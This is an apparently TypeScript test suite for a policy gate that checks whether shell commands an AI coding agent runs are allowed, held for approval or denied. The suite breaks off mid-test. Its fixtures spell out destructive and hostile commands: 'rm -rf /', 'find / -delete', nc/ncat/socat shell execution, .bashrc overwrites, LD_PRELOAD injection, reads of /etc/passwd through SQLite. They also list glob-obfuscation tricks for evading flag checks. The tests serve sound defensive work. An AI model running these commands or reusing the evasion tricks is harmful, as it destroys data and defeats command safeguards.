import { describe, expect, test } from 'bun:test';
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { PolicyGate } from './index.ts';
import { checkNcatArgs } from './product-reach-rules.ts';
import { walkShellCommand } from './shell-ast/index.ts';
import { globCanMatchLeadingChar } from './shell-ast/option-flag-specs.ts';

function withTempDirs(fn: (ws: string, fakeHome: string, gvHome: string) => void | Promise<void>): Promise<void> {
  const root = mkdtempSync(join(tmpdir(), 'gv-policy-hardening-'));
  const ws = join(root, 'ws');
  const fakeHome = join(root, 'home');
  const gvHome = join(fakeHome, '.goodvibes');
  mkdirSync(ws, { recursive: true });
  mkdirSync(join(gvHome, 'v4'), { recursive: true });
  return Promise.resolve()
    .then(() => fn(ws, fakeHome, gvHome))
    .finally(() => {
      rmSync(root, { recursive: true, force: true });
    });
}

describe('Policy glob brackets, digit short-flag clusters, container/build/network globs, DB CLIs, watchexec, and gdb', () => {
  test('glob bracket escaped/quoted close and POSIX named collating/equivalence symbols fail closed', async () => {
    // Unit-level glob matching proofs (both raw shell tokens and quote-removed tokens)
    expect(globCanMatchLeadingChar('[a\\]-]rf', '-')).toBe(true);
    expect(globCanMatchLeadingChar('[a"]"-]rf', '-')).toBe(true);
    expect(globCanMatchLeadingChar("[a']'-]rf", '-')).toBe(true);
    expect(globCanMatchLeadingChar('[a]-]rf', '-')).toBe(true);
    expect(globCanMatchLeadingChar('[a"-"z]rf', '-')).toBe(true);
    expect(globCanMatchLeadingChar('[a\\-z]rf', '-')).toBe(true);
    expect(globCanMatchLeadingChar("[a$'\\x5d'-]rf", '-')).toBe(true);
    expect(globCanMatchLeadingChar("''[-]rf", '-')).toBe(true);
    expect(globCanMatchLeadingChar('[[.hyphen.]]rf', '-')).toBe(true);
    expect(globCanMatchLeadingChar('[[=hyphen=]]rf', '-')).toBe(true);
    expect(globCanMatchLeadingChar('[[.commercial-at.]]list', '@')).toBe(true);
    expect(globCanMatchLeadingChar('[[.plus-sign.]]cmd', '+')).toBe(true);
    expect(globCanMatchLeadingChar('[a\\]+]cmd', '+')).toBe(true);
    expect(globCanMatchLeadingChar('[a\\]@]list', '@')).toBe(true);

    // Benign glob positive controls
    expect(globCanMatchLeadingChar('[a-z]*.ts', '-')).toBe(false);
    expect(globCanMatchLeadingChar('[0-9]*', '-')).toBe(false);
    expect(globCanMatchLeadingChar('[a-z][0-9].ts', '-')).toBe(false);
    expect(globCanMatchLeadingChar('src/*.ts', '-')).toBe(false);
    expect(globCanMatchLeadingChar('[a-z]]*.ts', '-')).toBe(false);
    expect(globCanMatchLeadingChar('[a-z]*.txt', '@')).toBe(false);
    expect(globCanMatchLeadingChar('[a-z]*.ts', '+')).toBe(false);

    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const denyCmd of [
        'rm [a\\]-]rf /',
        'rm [a"]"-]rf /',
        "rm [a']'-]rf /",
        'rm [a"-"z]rf /',
        'rm [a\\-z]rf /',
        'rm [[.hyphen.]]rf /',
        'rm [[=hyphen=]]rf /',
        'chmod [a\\]-]R 000 /',
        'chmod [[.hyphen.]]R 000 /',
        'find / [a\\]-]delete',
        'find / [[.hyphen.]]delete',
      ]) {
        expect(gate.checkNeverRun(denyCmd, ws), `expected checkNeverRun hit for: ${denyCmd}`).toBeDefined();
        const res = await gate.evaluate({
          sessionId: 's-glob-deny',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: denyCmd,
          command: denyCmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected hard deny in yolo for: ${denyCmd}`).toBe('deny');
      }

      for (const askYoloCmd of [
        'curl [a\\]-]K https://example.com',
        'curl [[.hyphen.]]K https://example.com',
        'curl [a"-"z]K https://example.com',
        'rg [a\\]-]-pre foo .',
        'nvim [a\\]+]!id foo.txt',
        'nvim [[.plus-sign.]]!id foo.txt',
        '7z a out.7z [a\\]@]list.txt',
        '7z a out.7z [[.commercial-at.]]list.txt',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-glob-ask-yolo',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: askYoloCmd,
          command: askYoloCmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected yolo ask for: ${askYoloCmd}`).toBe('ask');
      }

      for (const askJvCmd of [
        'git reset [a\\]-]-hard',
        'git reset [[.hyphen.]]-hard',
        'curl [a\\]-]o .bashrc https://example.com',
        'curl [[.hyphen.]]o .bashrc https://example.com',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-glob-ask-jv',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: askJvCmd,
          command: askJvCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes ask for: ${askJvCmd}`).toBe('ask');
      }

      for (const safeCmd of [
        'ls [a-z]*.ts',
        'ls [0-9]*',
        'ls [a-z][0-9].ts',
        'ls src/*.ts',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-glob-safe',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: safeCmd,
          command: safeCmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected yolo allow for benign glob: ${safeCmd}`).toBe('allow');
      }
    });
  });

  test('digit-prefixed short-flag clusters are scanned across rsync, git, wget, and interpreters', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      const yoloAndJvAsks = [
        'rsync -4e "sh -c id" src host:/tmp/dst',
        'rsync -6e "sh -c id" src host:/tmp/dst',
        'rsync -0e "sh -c id" src host:/tmp/dst',
        'rsync -8e "sh -c id" src host:/tmp/dst',
        'git clone -4u "sh -c id" https://example.com/repo.git',
        'git clone -6u "sh -c id" https://example.com/repo.git',
        'git clone -4c core.sshCommand=id https://example.com/repo.git',
        'wget -4i /tmp/urls.txt',
        'wget -6i /tmp/urls.txt',
        "perl -0e 'system(\"id\")'",
      ];
      for (const cmd of yoloAndJvAsks) {
        for (const mode of ['yolo', 'just-vibes'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-digit-flag-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: cmd,
            command: cmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${cmd}`).toBe('ask');
        }
      }

      const jvDestructiveAsks = [
        'git push -4f origin main',
        'git push -6f origin main',
        'git push -4d origin feature',
        'git restore -S -2W foo.txt',
        'git restore -S -3W foo.txt',
        'git checkout -2f main',
        'git checkout -3B main',
      ];
      for (const cmd of jvDestructiveAsks) {
        const res = await gate.evaluate({
          sessionId: 's-digit-flag-jv',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: cmd,
          command: cmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes ask for: ${cmd}`).toBe('ask');
      }

      for (const safeCmd of [
        'git push -4 origin main',
        'git restore -S -2 foo.txt',
        'rsync -4 src dst',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-digit-flag-safe',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: safeCmd,
          command: safeCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes allow for benign digit flag: ${safeCmd}`).toBe('allow');
      }
    });
  });

  test('container, build, package-runner, socat, and ncat/nc analyzers guard globbed flags, keywords, and -- desyncs', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      const askCmds = [
        'docker run [-]v /:/mnt alpine true',
        'docker run [-]-mount type=bind,source=/,target=/mnt alpine true',
        'docker run [-]-volume /:/mnt alpine true',
        'podman run [-]v /:/mnt alpine true',
        'go test [-]-toolexec=sh ./...',
        'go test [-]exec=sh ./...',
        'go test ?exec=sh ./...',
        'cargo [-]-config=build.rustc-wrapper=sh check',
        'cargo [-]C /tmp/evil check',
        'swift [-]-package-path /tmp/evil build',
        'npm [-]-prefix /tmp/evil test',
        'pnpm [-]C /tmp/evil test',
        'yarn [-]-cwd /tmp/evil test',
        'nc [-]e /bin/sh 127.0.0.1 4444',
        'socat - [E]XEC:sh',
        'socat - [O]PEN:./.bashrc,creat',
      ];
      for (const cmd of askCmds) {
        for (const mode of ['yolo', 'just-vibes'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-glob-tool-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: cmd,
            command: cmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${cmd}`).toBe('ask');
        }
      }

      const hardDenyCmds = [
        'ncat [-]c "/usr/bin/find / -delete" 127.0.0.1 4444',
        'ncat [-]-sh-exec "/usr/bin/find / -delete" 127.0.0.1 4444',
        'ncat -p -- -c "/usr/bin/find / -delete" 127.0.0.1 4444',
        'ncat --sh "/usr/bin/find / -delete" 127.0.0.1 4444',
        'ncat --ex="/usr/bin/find / -delete" 127.0.0.1 4444',
        'socat - [S]YSTEM:"find ~ -delete"',
      ];
      for (const cmd of hardDenyCmds) {
        expect(gate.checkNeverRun(cmd, ws), `expected checkNeverRun hit for: ${cmd}`).toBeDefined();
        const res = await gate.evaluate({
          sessionId: 's-glob-tool-deny',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: cmd,
          command: cmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected yolo hard deny for: ${cmd}`).toBe('deny');
      }

      for (const safeCmd of [
        'docker run alpine echo hi',
        'go test ./...',
        'cargo check',
        'ncat example.com 80',
        'socat - TCP:example.com:80',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-glob-tool-safe',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: safeCmd,
          command: safeCmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected yolo allow for benign command: ${safeCmd}`).toBe('allow');
      }
    });
  });

  test('database CLI SQL comments, positional dynamic args, psql backticks/vars, and mysql short meta-commands fail closed', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      const yoloAndJvAsks = [
        `sqlite3 :memory: "SELECT readfile/*x*/('/etc/hostname')"`,
        `sqlite3 :memory: "SELECT writefile/*x*/('/tmp/pwn','hi')"`,
        `sqlite3 :memory: "SELECT load_extension/*x*/('/tmp/pwn.so')"`,
        'sqlite3 :memory: ".$CMD"',
        'duckdb :memory: ".$CMD"',
        "psql -X -c '\\echo `id`'",
        "psql -X -c '\\set x `id`'",
        "psql -X <<< 'SELECT 1\\! id'",
        "psql -X <<< 'SELECT 1\\g|id'",
        "mysql <<< '\\P sh -c id'",
        "mariadb <<< '\\P sh -c id'",
        "mysql <<< '\\T /tmp/out'",
        "mysql <<< 'SELECT 1 \\! id'",
      ];
      for (const cmd of yoloAndJvAsks) {
        for (const mode of ['yolo', 'just-vibes'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-db-exec-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: cmd,
            command: cmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${cmd}`).toBe('ask');
        }
      }

      const jvDestructiveAsks = [
        "psql -X <<< 'SELECT 1\\i drop.sql'",
        "psql -X -v a=DROP -v b=TABLE <<< ':a :b users;'",
        "psql -X -v a=DROP -v b=TABLE -c ':a :b users;'",
        "psql -X <<< '\\set a DROP\n:a TABLE users;'",
        "mysql <<< 'SELECT 1 \\. drop.sql'",
      ];
      for (const cmd of jvDestructiveAsks) {
        const res = await gate.evaluate({
          sessionId: 's-db-ddl-jv',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: cmd,
          command: cmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes ask for: ${cmd}`).toBe('ask');
      }

      for (const safeCmd of [
        'sqlite3 app.db "SELECT 1"',
        'psql -X -c "SELECT 1"',
        'mysql -e "SELECT 1"',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-db-safe',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: safeCmd,
          command: safeCmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected yolo allow for benign DB command: ${safeCmd}`).toBe('allow');
      }
    });
  });

  test('watchexec multi-optional-flag and clustered-option tail walking preserves inner command inspection and hard-deny rails', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      const catastrophicCmd = 'watchexec --log-file w.log --poll 1s /usr/bin/find / -delete';
      expect(gate.checkNeverRun(catastrophicCmd, ws)).toBeDefined();
      const catRes = await gate.evaluate({
        sessionId: 's-watchexec-deny',
        workspaceRoot: ws,
        toolName: 'exec',
        riskClass: 'exec',
        summary: catastrophicCmd,
        command: catastrophicCmd,
        goodvibesHomes: [gvHome],
        mode: 'yolo',
      });
      expect(catRes.action).toBe('deny');

      const ownerGate = new PolicyGate({ neverRunPatterns: [{ id: 'no-git-push', pattern: 'git push', label: 'no git push' }] });
      const ownerCmd = 'watchexec --log-file w.log --poll 1s /bin/sh -c "git -C . push"';
      expect(ownerGate.checkNeverRun(ownerCmd, ws)).toBeDefined();
      const ownerRes = await ownerGate.evaluate({
        sessionId: 's-watchexec-owner-deny',
        workspaceRoot: ws,
        toolName: 'exec',
        riskClass: 'exec',
        summary: ownerCmd,
        command: ownerCmd,
        goodvibesHomes: [gvHome],
        mode: 'yolo',
      });
      expect(ownerRes.action).toBe('deny');

      const yoloScriptRes = await gate.evaluate({
        sessionId: 's-watchexec-yolo',
        workspaceRoot: ws,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'watchexec --log-file w.log --poll 1s /bin/sh -c /tmp/evil.sh',
        command: 'watchexec --log-file w.log --poll 1s /bin/sh -c /tmp/evil.sh',
        goodvibesHomes: [gvHome],
        mode: 'yolo',
      });
      expect(yoloScriptRes.action).toBe('ask');

      for (const jvCmd of [
        'watchexec --log-file w.log -c clear /usr/bin/rm -f /tmp/file',
        'watchexec --log-file w.log --poll 1s /usr/bin/unlink /tmp/important',
        'watchexec -n --log-file w.log --poll 1s /usr/bin/truncate -s 0 /tmp/important',
        'watchexec --log-file w.log -rw src /usr/bin/rm -f /tmp/file',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-watchexec-jv',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: jvCmd,
          command: jvCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes ask for: ${jvCmd}`).toBe('ask');
      }
    });
  });

  test('gdb getopt_long_only prefix abbreviations enforce hard-deny never-run rails and owner rules', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const cmd of [
        'gdb -batch -eval "!rm -rf /"',
        'gdb -batch --eval="!chmod -R 000 /"',
        'gdb -batch -eval "shell /usr/bin/find / -delete"',
        'gdb -batch -init-eval "shell /usr/bin/find / -delete"',
        'gdb -batch --eval-c "pipe info proc | /usr/bin/find / -delete"',
      ]) {
        expect(gate.checkNeverRun(cmd, ws), `expected checkNeverRun hit for: ${cmd}`).toBeDefined();
        const res = await gate.evaluate({
          sessionId: 's-gdb-deny',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: cmd,
          command: cmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected yolo hard deny for: ${cmd}`).toBe('deny');
      }

      const ownerGate = new PolicyGate({ neverRunPatterns: [{ id: 'no-git-push', pattern: 'git push', label: 'no git push' }] });
      const ownerCmd = 'gdb -batch -eval "shell git -C . push"';
      expect(ownerGate.checkNeverRun(ownerCmd, ws)).toBeDefined();
      const ownerRes = await ownerGate.evaluate({
        sessionId: 's-gdb-owner-deny',
        workspaceRoot: ws,
        toolName: 'exec',
        riskClass: 'exec',
        summary: ownerCmd,
        command: ownerCmd,
        goodvibesHomes: [gvHome],
        mode: 'yolo',
      });
      expect(ownerRes.action).toBe('deny');

      for (const scriptCmd of [
        'gdb -batch -com /tmp/evil.gdb',
        'gdb -batch -init-com /tmp/evil.gdb',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-gdb-script-ask',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: scriptCmd,
          command: scriptCmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected yolo ask for: ${scriptCmd}`).toBe('ask');
      }
    });
  });

  test('globCanMatchLeadingChar strict simple-allowlist blocks quoted/escaped/line-continued brackets and extglobs across all rails', async () => {
    for (const tricky of [
      "[''!a]rf",
      '[""!a]rf',
      "[$''!a]rf",
      "[''^a]rf",
      "[[:punct':']]rf",
      '[[:punct\\:]]rf',
      '[[\\\n:punct:]]rf',
      '@\\\n(a|-rf)',
      "@''(a|-rf)",
      '[a\\]-]rf',
      '[a"]"-]rf',
      '[[.hyphen.]]rf',
      '[a]]-]rf',
    ]) {
      expect(globCanMatchLeadingChar(tricky, '-'), `expected fail-closed true for: ${tricky}`).toBe(true);
    }

    for (const benign of [
      '[a-z]*.ts',
      '[0-9]*',
      '[A-Za-z0-9_]*',
      '[a-z][0-9].ts',
      'src/*.ts',
      './*.json',
      "'src/'*.ts",
      '"./"*.json',
    ]) {
      expect(globCanMatchLeadingChar(benign, '-'), `expected benign false for: ${benign}`).toBe(false);
    }

    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const denyCmd of [
        "find /etc [''!a]delete",
        "find /etc [[:punct':']]delete",
        "find /usr [''!a]delete",
      ]) {
        expect(gate.checkNeverRun(denyCmd, ws), `expected checkNeverRun hit for: ${denyCmd}`).toBeDefined();
        const res = await gate.evaluate({
          sessionId: 's-glob-allowlist-deny',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: denyCmd,
          command: denyCmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected yolo hard deny for: ${denyCmd}`).toBe('deny');
      }

      for (const askBothCmd of [
        "docker run [''!a]v /:/host alpine",
        "curl [[:punct':']]K cfg https://example.com",
        "vim [''!a]!id foo",
        "7z a x.7z [''!a]list",
        "rg [''!a]-pre foo .",
        "sed [''!a]e 's/a/id/e' foo",
        "awk [''!a]f evil.awk foo",
        "tar [''!a]I sh -cf a.tar foo",
        "rsync [''!a]e sh a b",
        "ssh [''!a]F /tmp/cfg host",
        "sqlite3 db.sqlite [''!a]init evil.sql",
        "psql [''!a]f evil.sql",
      ]) {
        for (const mode of ['just-vibes', 'yolo'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-glob-allowlist-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: askBothCmd,
            command: askBothCmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${askBothCmd}`).toBe('ask');
        }
      }

      for (const askJvCmd of [
        "docker system prune [''!a]-volumes",
        "find . [''!a]delete",
        "curl [''!a]o ~/.bashrc https://evil.example/x",
        "sort [''!a]o ~/.bashrc foo",
        'curl [a"-"z]o ~/.bashrc https://evil.example/x',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-glob-allowlist-jv',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: askJvCmd,
          command: askJvCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes ask for: ${askJvCmd}`).toBe('ask');
      }
    });
  });

  test('container clustered global short value flags trigger product-reach guards across docker and podman', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const cmd of [
        'docker -Dl info compose up',
        'podman -Dl info compose up',
        'docker -Dl info buildx bake',
        'docker -Dl info volume create -o o=bind -o device=/',
        'docker -Dl info volume create --opt o=bind --opt device=/',
        'docker -Dl info build /',
        'docker -Dl info cp / ctr:/x',
        'docker -Dc default compose up',
        'docker -DH unix:///var/run/docker.sock compose up',
        'docker-compose -f ps up',
      ]) {
        for (const mode of ['just-vibes', 'yolo'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-ctr-cluster-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: cmd,
            command: cmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${cmd}`).toBe('ask');
        }
      }

      const benign = await gate.evaluate({
        sessionId: 's-ctr-cluster-benign',
        workspaceRoot: ws,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'docker -Dl info ps',
        command: 'docker -Dl info ps',
        goodvibesHomes: [gvHome],
        mode: 'just-vibes',
      });
      expect(benign.action).toBe('allow');
    });
  });

  test('watchexec clustered/attached -E env injection and --workdir / trigger product-reach guards', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const cmd of [
        'watchexec -nE LD_PRELOAD=/tmp/evil.so ls',
        'watchexec -nE BASH_ENV=/tmp/pwn.sh ls',
        'watchexec -nE PATH=/evil ls',
        'watchexec -nE HOME=/tmp/fake ls',
        'watchexec -rE PATH=/evil ls',
        'watchexec -EPATH=/evil ls',
        'watchexec -n --workdir / ls',
        'watchexec -n --workdir=/ ls',
      ]) {
        for (const mode of ['just-vibes', 'yolo'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-wx-env-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: cmd,
            command: cmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${cmd}`).toBe('ask');
        }
      }

      const benign = await gate.evaluate({
        sessionId: 's-wx-benign',
        workspaceRoot: ws,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'watchexec -n --workdir . echo hello',
        command: 'watchexec -n --workdir . echo hello',
        goodvibesHomes: [gvHome],
        mode: 'just-vibes',
      });
      expect(benign.action).toBe('allow');
    });
  });

  test('database CLI guards catch quoted SQLite functions, VACUUM INTO/ATTACH, DuckDB file/ext SQL, psql \\g(OPTS) & multi--c vars, and MySQL executable comments', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      const mysqlExecCommentScript = join(ws, 'cond-drop.sql');
      writeFileSync(mysqlExecCommentScript, 'SELECT 1; /*!50000 DROP TABLE users */;\n', 'utf8');
      const psqlVarScript = join(ws, 'use-var.sql');
      writeFileSync(psqlVarScript, ':a TABLE users;\n', 'utf8');

      for (const reachCmd of [
        'sqlite3 :memory: "SELECT \\"readfile\\"(\'/etc/hostname\');"',
        'sqlite3 :memory: "SELECT [readfile](\'/etc/hostname\');"',
        "sqlite3 :memory: $'SELECT `readfile`(\\'/etc/hostname\\');'",
        'sqlite3 :memory: "SELECT \\"writefile\\"(\'/tmp/out\', \'pwn\');"',
        'sqlite3 :memory: "SELECT \\"load_extension\\"(\'/tmp/evil.so\');"',
        'sqlite3 :memory: \'SELECT "edit"(1, "sh -c id");\'',
        'sqlite3 :memory: "VACUUM INTO \'/tmp/dump.sqlite\'"',
        'sqlite3 :memory: "VACUUM main INTO \'/tmp/dump.sqlite\'"',
        'sqlite3 :memory: "ATTACH DATABASE \'/etc/passwd\' AS x"',
        'duckdb -c "COPY (SELECT 1) TO \'~/.bashrc\'"',
        'duckdb -c "SELECT * FROM read_text(\'/etc/passwd\')"',
        'duckdb -c "SELECT * FROM \\"read_text\\"(\'/etc/passwd\')"',
        'duckdb -c "INSTALL httpfs; LOAD httpfs;"',
        "psql -c 'SELECT 1 \\g(format=unaligned) |id'",
        "psql -c 'SELECT 1 \\gx(format=csv)|id'",
        "psql -c 'SELECT 1 \\g(tuples_only=on) /tmp/out'",
      ]) {
        for (const mode of ['just-vibes', 'yolo'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-db-reach-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: reachCmd,
            command: reachCmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${reachCmd}`).toBe('ask');
        }
      }

      for (const unrecCmd of [
        "psql -c '\\set a DROP' -c ':a TABLE users'",
        "psql -c '\\gset' -c ':a TABLE users'",
        "psql -c '\\getenv x FOO' -c ':x TABLE users'",
        `psql -c '\\set a DROP' -f ${psqlVarScript}`,
        "mysql -e 'SELECT 1; /*!50000 DROP*/ /*!50000 TABLE users */'",
        `mysql -e 'source ${mysqlExecCommentScript}'`,
        "mysql -e 'DROP TEMPORARY TABLE users'",
        "psql -c 'DROP MATERIALIZED VIEW users'",
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-db-unrec-jv',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: unrecCmd,
          command: unrecCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes ask for: ${unrecCmd}`).toBe('ask');
      }

      for (const benignDbCmd of [
        'sqlite3 :memory: "SELECT 1;"',
        'psql -c "SELECT 1;"',
        'mysql -e "SELECT 1;"',
        'duckdb -c "SELECT 1;"',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-db-benign',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: benignDbCmd,
          command: benignDbCmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected benign allow for: ${benignDbCmd}`).toBe('allow');
      }
    });
  });

  test('GNU getopt_long/getopt_long_only unique prefix abbreviations and lldb recovery preserve hard-deny never-run rails', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const denyCmd of [
        'ncat --e="rm -rf /" 127.0.0.1 80',
        'ncat --e "rm -rf /" 127.0.0.1 80',
        "gdb -batch -ev '!rm -rf /'",
        "gdb -batch -eva '!rm -rf /'",
        "gdb -batch --ev='!rm -rf /'",
        'env --sp="rm -rf /"',
        'env --split="rm -rf /"',
        'script --com="rm -rf /" -q /dev/null',
        'su --com="rm -rf /"',
        'su --ses="rm -rf /"',
        'runuser --com="rm -rf /" -u root',
        'flock --com="rm -rf /" /tmp/lock',
        "lldb --unknown -k 'shell rm -rf /'",
        "lldb --unknown -o'!rm -rf /'",
      ]) {
        expect(gate.checkNeverRun(denyCmd, ws), `expected checkNeverRun hit for: ${denyCmd}`).toBeDefined();
        const res = await gate.evaluate({
          sessionId: 's-getopt-deny',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: denyCmd,
          command: denyCmd,
          goodvibesHomes: [gvHome],
          mode: 'yolo',
        });
        expect(res.action, `expected yolo hard deny for: ${denyCmd}`).toBe('deny');
      }

      // Direct unit check for checkNcatArgs `--` desync defense-in-depth
      const walked = walkShellCommand('ncat --sou -- [[:punct:]]e id', { cwd: ws, readScripts: false });
      const ncatProg = walked.programs.find((p) => p.program === 'ncat');
      expect(ncatProg).toBeDefined();
      const ncatHit = checkNcatArgs('ncat', ncatProg!.words);
      expect(ncatHit?.reachesProduct).toBe(true);
    });
  });

  test('bun and deno subcommands fail closed on globbed config/preload options while allowing benign path globs', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const cmd of [
        'bun test [-][c] evil.toml',
        'bun test [-][-]preload evil.ts',
        'bun test ?c evil.toml',
        'bun build [-][c] evil.toml src/index.ts',
        'bun install [-][c] evil.toml',
        'deno check [-][c] evil.json',
        'deno lint [-][c] evil.json',
        'bun x [-][p] evil pkg',
      ]) {
        for (const mode of ['just-vibes', 'yolo'] as const) {
          const res = await gate.evaluate({
            sessionId: `s-interp-glob-${mode}`,
            workspaceRoot: ws,
            toolName: 'exec',
            riskClass: 'exec',
            summary: cmd,
            command: cmd,
            goodvibesHomes: [gvHome],
            mode,
          });
          expect(res.action, `expected ${mode} ask for: ${cmd}`).toBe('ask');
        }
      }

      const benign = await gate.evaluate({
        sessionId: 's-interp-glob-benign',
        workspaceRoot: ws,
        toolName: 'exec',
        riskClass: 'exec',
        summary: 'bun test src/[a-z]*.test.ts',
        command: 'bun test src/[a-z]*.test.ts',
        goodvibesHomes: [gvHome],
        mode: 'just-vibes',
      });
      expect(benign.action).toBe('allow');
    });
  });

  test('socat and ncat file writers enforce run-by-itself hardBoundary and same-command script write tracking', async () => {
    await withTempDirs(async (ws, _fakeHome, gvHome) => {
      const gate = new PolicyGate();

      for (const cmd of [
        'socat -u - CREATE:~/.bashrc',
        'socat -u - OPEN:~/.bashrc,creat',
        'socat -u - ~/.bashrc',
        'socat -lf ~/.bashrc - -',
        'ncat -o ~/.bashrc 1.2.3.4 80',
        'ncat --output ~/.bashrc 1.2.3.4 80',
        'ncat -vo ~/.bashrc 1.2.3.4 80',
        'ncat -x ~/.bashrc 1.2.3.4 80',
      ]) {
        const res = await gate.evaluate({
          sessionId: 's-net-rbi-jv',
          workspaceRoot: ws,
          toolName: 'exec',
          riskClass: 'exec',
          summary: cmd,
          command: cmd,
          goodvibesHomes: [gvHome],
          mode: 'just-vibes',
        });
        expect(res.action, `expected just-vibes ask for: ${cmd}`).toBe('ask');
        if (res.action === 'ask') {
